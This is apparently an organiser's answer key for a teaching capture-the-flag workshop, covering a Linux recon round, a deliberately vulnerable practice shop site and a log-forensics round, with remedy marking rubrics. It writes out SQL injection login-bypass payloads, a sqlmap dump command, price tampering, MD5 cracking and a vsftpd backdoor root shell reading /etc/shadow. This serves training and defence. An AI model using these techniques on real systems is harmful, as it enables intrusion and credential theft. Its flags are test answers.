# Instructor Guide: answers, walkthroughs and marking

**Organisers only. Do not share with participants.**

Placeholders: `<HOST>` = `LAB_HOST` from `.env`. The practice machine is always `10.10.50.77`.

## Day-of runbook

| Time | Action in admin panel |
|---|---|
| before 9:00 | `docker compose up -d`, run `python3 tools/selftest.py` (expect 45/45). Create teams, print slips. Open `/scoreboard?tv=1` on the projector. |
| 9:15 | Hand out slips. Teams log in. Watch **Monitor** to see everyone online. |
| 10:15 | **Open CTF 1**. Post an announcement. |
| 10:40 | Announcement: "5 minutes left". |
| 10:45 | **Close CTF 1**. Announce the round winners (Leaderboard → CTF 1 tab). |
| 13:15 | **Open CTF 2**. |
| 13:45 | **Close CTF 2**. Grade remedies in **Reviews**, then announce. |
| 14:05 | **Open CTF 3**. |
| 14:25 | Optional: **Freeze** the leaderboard for suspense. |
| 14:30 | **Close CTF 3**. Grade findings. **Unfreeze**, announce the winners, export the scoreboard CSV. |

Verbal hint from an organiser: **Teams → −5 hint** on that team's row.

---

## CTF 1 · Find the Flag (Basic): 100 pts

Teams SSH to the jumpbox: `ssh lab01@<HOST> -p 2222` (password on the slip and the *My team* page).

| # | Challenge | Pts | Answer | How |
|---|---|---|---|---|
| 1 | Hidden in plain sight | 10 | `FLAG{h1dd3n_f1l3s_st4rt_w1th_4_d0t}` | `ls -la ~/workshop/notes` → `cat ~/workshop/notes/.flag.txt` (`flag.txt` is a decoy) |
| 2 | Where is the practice machine? | 15 | `FLAG{10.10.50.77}` | `ip a` shows `10.10.50.10/24` → `nmap -sn 10.10.50.0/24` → `practice-machine (10.10.50.77)`. `.1` is the network gateway (all ports filtered), not the practice machine. |
| 3 | Count the open doors | 15 | `FLAG{5}` | `nmap -p- 10.10.50.77` → 21, 22, 23, 80, 3306 |
| 4 | Read the welcome message | 20 | `FLAG{b4nn3r_gr4bb1ng_r3v34ls_s3cr3ts}` | `nc 10.10.50.77 21` (FTP banner) or `nmap -sV` |
| 5 | Sniffed login | 20 | `FLAG{svc_backup}` | Wireshark: `ftp` filter → `USER svc_backup` … `230 Login successful`. The `anonymous` login failed (530): a distractor. The password `Backup@2026` is also visible, which makes the point about cleartext protocols. |
| 6 | Locked out | 20 | `FLAG{chm0d_f1x3s_p3rm1ss10ns}` | `ls -l ~/workshop/locked` → `----------` → `chmod u+r ~/workshop/locked/flag.txt` → `cat` |

If a team breaks their files: `docker compose exec jumpbox setup-lab-user lab01`.

### Certificates during the event (request and approval)

- Any team can ask, at any time, in **My team > Certificate**, where it also types the names to print. The certificate shows how many challenges it had completed when it asked, in total and per CTF. A written task counts once an organiser has marked it, the same as on the Challenges page.
- It is a "Certificate of Completion" when at least one CTF is fully done, otherwise a "Certificate of Participation".
- Organisers see requests in the admin menu under **Certificates**. Check the names, then **Approve** or **Decline** (with an optional message). A declined team can ask again.
- After approval the team opens and prints it from **My team**. If it completes more challenges later, it can ask for an updated one, which replaces the old one. **Take back approval** removes it.
- This is separate from the final certificates with rank and score, which are released in **Settings**.
- **Settings > Announcements** can also show a message as a pop-up, with a button for the first link in it. Each team sees it once per browser.

## CTF 2 · Break the Practice Website (Intermediate): 100 pts + 25 bonus

Target: `http://<HOST>:8081` (ByteBazaar).

| # | Challenge | Pts | Answer | How |
|---|---|---|---|---|
| 1 | Outdated server | 15 | `FLAG{2.4.29}` (also accepts `Apache/2.4.29`, `Apache 2.4.29`) | `curl -I http://<HOST>:8081` → `Server: Apache/2.4.29 (Ubuntu)`; Nikto reports it as outdated. |
| 2 | The unlinked page | 20 | `FLAG{h1dd3n_d1r3ct0r13s_4r3_n0t_s3cur1ty}` | `gobuster dir -u http://<HOST>:8081 -w /usr/share/wordlists/dirb/common.txt` → `/backup` (301) → `/backup/notes.txt` |
| 3 | Name your own price | 20 | `FLAG{n3v3r_trust_th3_cl13nt_pr1c3}` | Burp: intercept *Buy now* on the Golden Flag, change `price=5000` to `price=0` (any value from 0 to 100) → forward. Browser DevTools also works. |
| 4 | Who needs a password? | 25 | `FLAG{sql_1nj3ct10n_byp4ss3s_l0g1n}` | Username `admin' -- ` (any password). A `'` alone shows the SQL error and the query. sqlmap: `sqlmap -u "http://<HOST>:8081/login?username=a&password=b" -p username --batch --dump` also dumps the `users` table, including the student hash for #5. The database is read-only, so nobody can break it for others. |
| 5 | Crack the hash | 20 | `FLAG{butterfly}` | `hashes.txt` = `student:9fd8301a...` (raw MD5). `sudo gunzip /usr/share/wordlists/rockyou.txt.gz; john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt` |

### Remedy bonus: model answers (award 0–5 in Reviews)

| Challenge | Full marks if they mention… |
|---|---|
| Outdated server | **Regular patching**/upgrade to a supported version; hide version banners (`ServerTokens Prod`, `ServerSignature Off`, remove `X-Powered-By`). |
| Unlinked page | Remove backups and internal files from the web root; require authentication or access control; disable directory listing. Obscurity is not security. |
| Name your own price | **Server-side validation**: the server looks up the price from its own database and never trusts client values; input validation. |
| SQL injection | **Parameterised queries / prepared statements** (or an ORM); input validation as defence in depth; least-privilege DB account; don't show SQL errors to users. |
| Crack the hash | **Salted, slow password hashing** (bcrypt, scrypt or Argon2), never MD5; strong password policy; **multi-factor authentication**; account lockout or rate limiting. |

Suggested marking: 5 = correct, specific remedy; 3 = right idea but vague; 0–1 = wrong or missing.

## CTF 3 · Defender's Challenge (Advanced): 100 pts

Scenario: 19 Dec 2026, victim `192.168.56.101`, attacker `192.168.56.66`.

### Master timeline (all times IST)

| Time | Event | Evidence |
|---|---|---|
| 09:41:12 | `.23` scans 20 common ports (noise) | pcap |
| 09:52:03 | `.41` scans 100 ports ×3 passes + downloads a 1.4 MB PDF (most packets, a distractor) | pcap, access.log |
| **10:04:07** | **R** Attacker `.66` port-scans ~1000 ports | pcap; Wazuh 86601 / 5706 |
| **10:06:45** | Attacker's first web request `GET /` | access.log |
| **10:09:30** | **S** gobuster directory brute force begins (`/backups` 200 at 10:09:41) | access.log; Wazuh 31151 at 10:09:58 |
| **10:14:52** | **P** SQL injection login bypass (`admin' OR '1'='1' --`) → 302 to /dashboard | access.log; Wazuh 31103 |
| 10:21:37 | FTP `USER nmCrv:)`: vsftpd 2.3.4 backdoor trigger (Metasploit `exploit/unix/ftp/vsftpd_234_backdoor`) | pcap; auth.log; Wazuh 100200 |
| **10:21:40** | **T** Root shell on TCP 6200: `id`, `uname -a`, `cat /etc/shadow` | pcap; Wazuh **100201** (level 15) at 10:21:41 |
| **10:23:05** | **Q** `useradd support2` (persistence) | auth.log; Wazuh 5902 |
| 10:23:19 | Password set for `support2` | auth.log |
| 10:31:44 | Attacker logs in over SSH as `support2` | auth.log |

| # | Challenge | Pts | Answer | How |
|---|---|---|---|---|
| 1 | The loudest scanner | 15 | `FLAG{192.168.56.66}` | SYN-only filter, count distinct destination ports per source: `.66` ≈ 1000, `.41` = 100, `.23` = 20. **Trap:** Statistics → Endpoints shows `.41` with the most packets. |
| 2 | First hidden page | 15 | `FLAG{/backups}` (also `/backups/`) | `grep gobuster access.log \| grep '" 200 '` → first is `/backups` at 10:09:41 |
| 3 | First contact | 15 | `FLAG{10:06:45}` | `grep 192.168.56.66 access.log \| head -1` |
| 4 | Build the timeline | 20 | `FLAG{RSPTQ}` (also with commas, dashes, spaces or `>`) | R 10:04:07 → S 10:09:30 → P 10:14:52 → T 10:21:40 → Q 10:23:05 |
| 5 | Find the Wazuh alert | 15 | `FLAG{100201}` | `grep '"level": 15' wazuh_alerts.json` → rule 100201 "Backdoor shell: root shell opened on TCP port 6200" |
| 6 | Write the finding | 20 | manual | see rubric |

### Finding rubric (Reviews, 0–20)

| Part | 5 pts if… |
|---|---|
| Evidence | Correct attacker IP, at least 3 timestamps, specific log lines or alert IDs (e.g. Wazuh 100201, `USER nmCrv:)`, port 6200, `useradd support2`). |
| Risk | A rating with justification: **Critical** (unauthenticated remote root, public exploit). |
| Impact | Full system compromise: `/etc/shadow` read, persistence via the `support2` account, customer data in the web DB, possible lateral movement. |
| Remedy | Remove or upgrade vsftpd 2.3.4 (and block port 6200); delete `support2` and rotate all passwords; fix SQLi with parameterised queries; remove `/backups`; patch; firewall unused ports; monitor with Wazuh. Bonus: the response phases (contain → eradicate → recover → lessons learned). |

## Changing or adding challenges

Everything is editable in **Rounds & challenges**: text, points, flags (one per line), hints and costs, attached files, and remedy bonus. To make the changes the new default, edit `scoreboard/seed/challenges.json`, then **Settings → Re-seed** (this wipes solves).

If you change a flag inside a lab container (`lab/jumpbox/setup-lab-user.sh`, `lab/target/services.py`, `lab/webapp/app.py`), update the challenge's flag too, rebuild with `docker compose up -d --build`, and run `tools/selftest.py`.
